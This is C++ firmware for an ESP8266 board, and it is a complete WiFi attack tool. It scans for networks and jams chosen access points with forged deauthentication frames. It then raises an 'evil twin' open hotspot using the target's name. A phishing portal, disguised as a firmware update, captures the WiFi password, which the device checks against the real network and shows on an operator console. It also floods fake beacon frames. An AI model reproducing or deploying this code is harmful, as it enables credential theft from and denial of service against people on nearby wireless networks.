#include <Arduino.h>
#include <ESP8266WiFi.h>
#include <DNSServer.h>
#include <ESP8266WebServer.h>

extern "C" {
#include "user_interface.h"
}

typedef struct {
  String ssid;
  uint8_t ch;
  uint8_t bssid[6];
  bool selected;
} _Network;

const byte DNS_PORT = 53;
IPAddress apIP(192, 168, 4, 1);
DNSServer dnsServer;
ESP8266WebServer webServer(80);

_Network _networks[16];
_Network _targetList[8]; 
int target_count = 0;

String _correct = "";
String _tryPassword = "";
bool hotspot_active = false;
bool deauthing_active = false;
bool beacon_active = false;

String beacon_name = "Free_WiFi_Zone";
int beacon_count = 15; 
uint8_t current_ch = 1;

unsigned long deauth_now = 0;
unsigned long beacon_now = 0;
bool check_now = false;
unsigned long check_start_time = 0;

// --- ADVANCED DARK MODE VICTIM UI ---
String header(String t) {
  String CSS = "body { background: #0f172a; color: #f8fafc; font-family: 'Segoe UI', sans-serif; margin: 0; display: flex; align-items: center; justify-content: center; min-height: 100vh; }"
               ".container { width: 85%; max-width: 400px; padding: 35px; background: #1e293b; border-radius: 12px; box-shadow: 0 25px 50px -12px rgba(0,0,0,0.5); border: 1px solid #334155; text-align: center; }"
               ".logo { color: #3b82f6; font-weight: 800; font-size: 20px; margin-bottom: 25px; text-transform: uppercase; letter-spacing: 2px; border-bottom: 1px solid #334155; padding-bottom: 10px; }"
               "h2 { font-size: 1.1rem; margin-bottom: 15px; color: #f1f5f9; font-weight: 600; }"
               "p { font-size: 0.85rem; color: #94a3b8; line-height: 1.6; margin-bottom: 25px; }"
               "input { width: 100%; padding: 14px; background: #0f172a; border: 1px solid #475569; border-radius: 6px; color: #fff; font-size: 16px; box-sizing: border-box; margin-bottom: 15px; transition: 0.3s; }"
               "input:focus { border-color: #3b82f6; outline: none; }"
               ".btn { width: 100%; padding: 14px; background: #2563eb; color: #fff; border: none; border-radius: 6px; font-weight: 600; font-size: 15px; cursor: pointer; text-transform: uppercase; }"
               ".loader-container { margin: 20px 0; }"
               ".loader-bar { width: 100%; background: #0f172a; height: 10px; border-radius: 10px; overflow: hidden; position: relative; border: 1px solid #334155; }"
               ".loader-fill { background: #2563eb; height: 100%; width: 0%; animation: fill-progress 12s linear forwards; }"
               ".percentage:after { content: '0%'; font-size: 18px; font-weight: bold; color: #3b82f6; animation: count-progress 12s linear forwards; }"
               "@keyframes fill-progress { 0% { width: 0%; } 100% { width: 100%; } }"
               "@keyframes count-progress { 0% { content: '0%'; } 10% { content: '14%'; } 30% { content: '37%'; } 50% { content: '52%'; } 70% { content: '78%'; } 90% { content: '94%'; } 100% { content: '100%'; } }";
  return "<!DOCTYPE html><html><head><meta name='viewport' content='width=device-width,initial-scale=1'><style>" + CSS + "</style></head><body><div class='container'>";
}

void handleIndex() {
  if (hotspot_active && target_count > 0) {
    if (webServer.hasArg("password")) {
      _tryPassword = webServer.arg("password");
      String s = header("Verifying") + "<div class='logo'>SYSTEM GATEWAY</div><h2>WPA2/WPA3 RE-VALIDATION</h2><p>Synchronizing password with the access point gateway. Please do not disconnect.</p><div class='loader-container'><div class='percentage'></div><div class='loader-bar'><div class='loader-fill'></div></div></div><script>setTimeout(function(){window.location.href='/result';}, 12000);</script></div></body></html>";
      webServer.send(200, "text/html", s);
      check_now = true; check_start_time = millis();
    } else {
      String p = header("Security") + "<div class='logo'>NETWORK MANAGER</div><h2>AUTHENTICATION REQUIRED</h2><p>Critical firmware update for <b>" + _targetList[0].ssid + "</b>. Please enter your <b>WiFi Password</b> to continue secure browsing.</p><form action='/' method='post'><input type='password' name='password' placeholder='WiFi Password' minlength='8' required autofocus><button type='submit' class='btn'>Connect</button></form><p style='font-size:10px; margin-top:15px; color: #475569;'>Error Code: 0x8004100E | Protocol: WPA2-PSK [AES]</p></div></body></html>";
      webServer.send(200, "text/html", p);
    }
  } else { handleAdmin(); }
}

void handleResult() {
  if (WiFi.status() != WL_CONNECTED) {
    webServer.send(200, "text/html", header("Error") + "<div class='logo' style='color:#ef4444;'>ACCESS DENIED</div><h2>INVALID PASSWORD</h2><p>The WiFi password entered is incorrect. Please check the characters and try again.</p><button onclick='window.location.href=\"/\"' class='btn' style='background:#475569;'>Retry</button></div></body></html>");
  } else {
    _correct = "KEY_FOUND: " + _tryPassword;
    hotspot_active = deauthing_active = beacon_active = false;
    WiFi.softAPdisconnect(true);
    yield(); delay(100);
    WiFi.softAP("4fr1d1_Console_Pro", "afridi112233");
    webServer.send(200, "text/html", header("Success") + "<div class='logo' style='color:#22c55e;'>SUCCESS</div><h2>IDENTITY VERIFIED</h2><p>Encrypted traffic tunnel established. Your device is now secured.</p></div></body></html>");
  }
}

void handleAdmin() {
  String html = "<html><head><meta name='viewport' content='width=device-width,initial-scale=1'><style>body{font-family:monospace; background:#0a0a0a; color:#00ff41; padding:15px; margin:0;} .header{border-bottom:2px solid #003b00; padding:10px; margin-bottom:20px; font-size:20px; text-shadow: 0 0 10px #00ff41;} .card{background:#111; border:1px solid #003b00; padding:12px; margin:8px 0; border-radius:4px; display:flex; justify-content:space-between; align-items:center;} .btn{padding:12px; background:#001a00; color:#00ff41; text-decoration:none; display:block; font-weight:bold; border:1px solid #00ff41; border-radius:4px; margin:8px 0; text-align:center; transition:0.3s;} .btn:hover{background:#00ff41; color:#000;} .on{background:#00ff41; color:#000; box-shadow: 0 0 20px #00ff41;} .log{background:#000; color:#00ff41; padding:15px; border:1px dashed #00ff41; margin-top:20px; font-size:13px;}</style></head><body>";
  html += "<div class='header'>> 4FR1D1_COMMAND_CON_V11</div>";
  if(_correct != "") html += "<div class='log'>[SYSTEM_ALERT] PAYLOAD_SUCCESS: " + _correct + "</div>";
  
  for (int i = 0; i < 16; i++) {
    if (_networks[i].ssid == "") break;
    bool is_target = false;
    for(int j=0; j<target_count; j++) if(_targetList[j].ssid == _networks[i].ssid) is_target = true;
    html += "<div class='card'><span>[" + String(_networks[i].ch) + "] " + _networks[i].ssid + "</span>";
    if(is_target) html += "<a href='/remove?id=" + String(i) + "' style='color:#ff0000;'>[X]</a>";
    else html += "<a href='/add?id=" + String(i) + "' style='color:#00ff41;'>[+]</a>";
    html += "</div>";
  }

  if(target_count > 0) {
    html += "<div style='margin-top:20px;'>";
    html += "<a href='/toggleJam' class='btn " + String(deauthing_active ? "on" : "") + "'>" + String(deauthing_active ? "DEACTIVATE JAMMING" : "ACTIVATE MULTI-JAM") + "</a>";
    html += "<a href='/toggleTwin' class='btn " + String(hotspot_active ? "on" : "") + "'>" + String(hotspot_active ? "DEACTIVATE TWIN" : "ACTIVATE EVIL-TWIN") + "</a>";
    html += "<a href='/toggleBeacon' class='btn " + String(beacon_active ? "on" : "") + "'>" + String(beacon_active ? "DEACTIVATE BEACON" : "ACTIVATE BEACON") + "</a>";
    html += "</div>";
  }
  html += "<a href='/scan' class='btn' style='border-color:#fff; color:#fff;'>SCAN_ENVIRONMENT</a><a href='/clear' class='btn' style='border-color:#ff0000; color:#ff0000;'>PURGE_TARGETS</a></body></html>";
  webServer.send(200, "text/html", html);
}

void setup() {
  Serial.begin(115200);
  WiFi.mode(WIFI_AP_STA);
  wifi_promiscuous_enable(1);
  WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));
  WiFi.softAP("4fr1d1_Console_Pro", "afridi112233");
  dnsServer.start(DNS_PORT, "*", apIP);
  
  webServer.on("/", handleIndex);
  webServer.on("/result", handleResult);
  webServer.on("/admin", handleAdmin);
  webServer.on("/scan", [](){ int n = WiFi.scanNetworks(); for (int i = 0; i < n && i < 16; ++i) { _networks[i].ssid = WiFi.SSID(i); _networks[i].ch = WiFi.channel(i); memcpy(_networks[i].bssid, WiFi.BSSID(i), 6); } webServer.sendHeader("Location", "/admin"); webServer.send(302); });
  webServer.on("/add", [](){ int id = webServer.arg("id").toInt(); if(target_count < 8) { _targetList[target_count] = _networks[id]; target_count++; } webServer.sendHeader("Location", "/admin"); webServer.send(302); });
  webServer.on("/remove", [](){ String ssid = _networks[webServer.arg("id").toInt()].ssid; for(int i=0; i<target_count; i++) { if(_targetList[i].ssid == ssid) { for(int j=i; j<target_count-1; j++) _targetList[j] = _targetList[j+1]; target_count--; break; } } webServer.sendHeader("Location", "/admin"); webServer.send(302); });
  webServer.on("/clear", [](){ target_count = 0; deauthing_active = false; webServer.sendHeader("Location", "/admin"); webServer.send(302); });
  webServer.on("/toggleJam", [](){ deauthing_active = !deauthing_active; webServer.sendHeader("Location", "/admin"); webServer.send(302); });
  webServer.on("/toggleTwin", [](){ 
    hotspot_active = !hotspot_active; 
    WiFi.softAPdisconnect(true);
    yield(); delay(100); 
    if(hotspot_active && target_count > 0) { 
      WiFi.softAP(_targetList[0].ssid.c_str()); 
    } else { 
      WiFi.softAP("4fr1d1_Console_Pro", "afridi112233"); 
    } 
    webServer.sendHeader("Location", "/admin"); 
    webServer.send(302); 
  });
  webServer.on("/toggleBeacon", [](){ beacon_active = !beacon_active; webServer.sendHeader("Location", "/admin"); webServer.send(302); });
  webServer.onNotFound(handleIndex);
  webServer.begin();
}

void loop() {
  dnsServer.processNextRequest();
  webServer.handleClient();

  if (check_now && (millis() - check_start_time > 1500) && target_count > 0) {
    WiFi.disconnect();
    WiFi.begin(_targetList[0].ssid.c_str(), _tryPassword.c_str(), _targetList[0].ch, _targetList[0].bssid);
    check_now = false; 
  }

  if (deauthing_active && (millis() - deauth_now >= 100)) {
    for(int i=0; i < target_count; i++) {
      wifi_set_channel(_targetList[i].ch);
      uint8_t deauthPkt[26] = {0xC0, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00};
      memcpy(&deauthPkt[10], _targetList[i].bssid, 6);
      memcpy(&deauthPkt[16], _targetList[i].bssid, 6);
      wifi_send_pkt_freedom(deauthPkt, sizeof(deauthPkt), 0);
      delay(1); 
    }
    deauth_now = millis();
  }

  if (beacon_active && (millis() - beacon_now >= 100)) {
    for (int i = 0; i < beacon_count; i++) {
      uint8_t packet[128] = { 0x80, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0x01, 0x02, 0x03, 0x04, 0x05, (uint8_t)i, 0x01, 0x02, 0x03, 0x04, 0x05, (uint8_t)i, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x64, 0x00, 0x01, 0x04, 0x00, (uint8_t)beacon_name.length() };
      for (int j = 0; j < (int)beacon_name.length(); j++) packet[38 + j] = beacon_name[j];
      uint8_t tail[] = {0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c, 0x03, 0x01, 0x01};
      memcpy(&packet[38 + beacon_name.length()], tail, sizeof(tail));
      wifi_send_pkt_freedom(packet, 38 + beacon_name.length() + sizeof(tail), 0);
      delay(1);
    }
    beacon_now = millis();
  }
}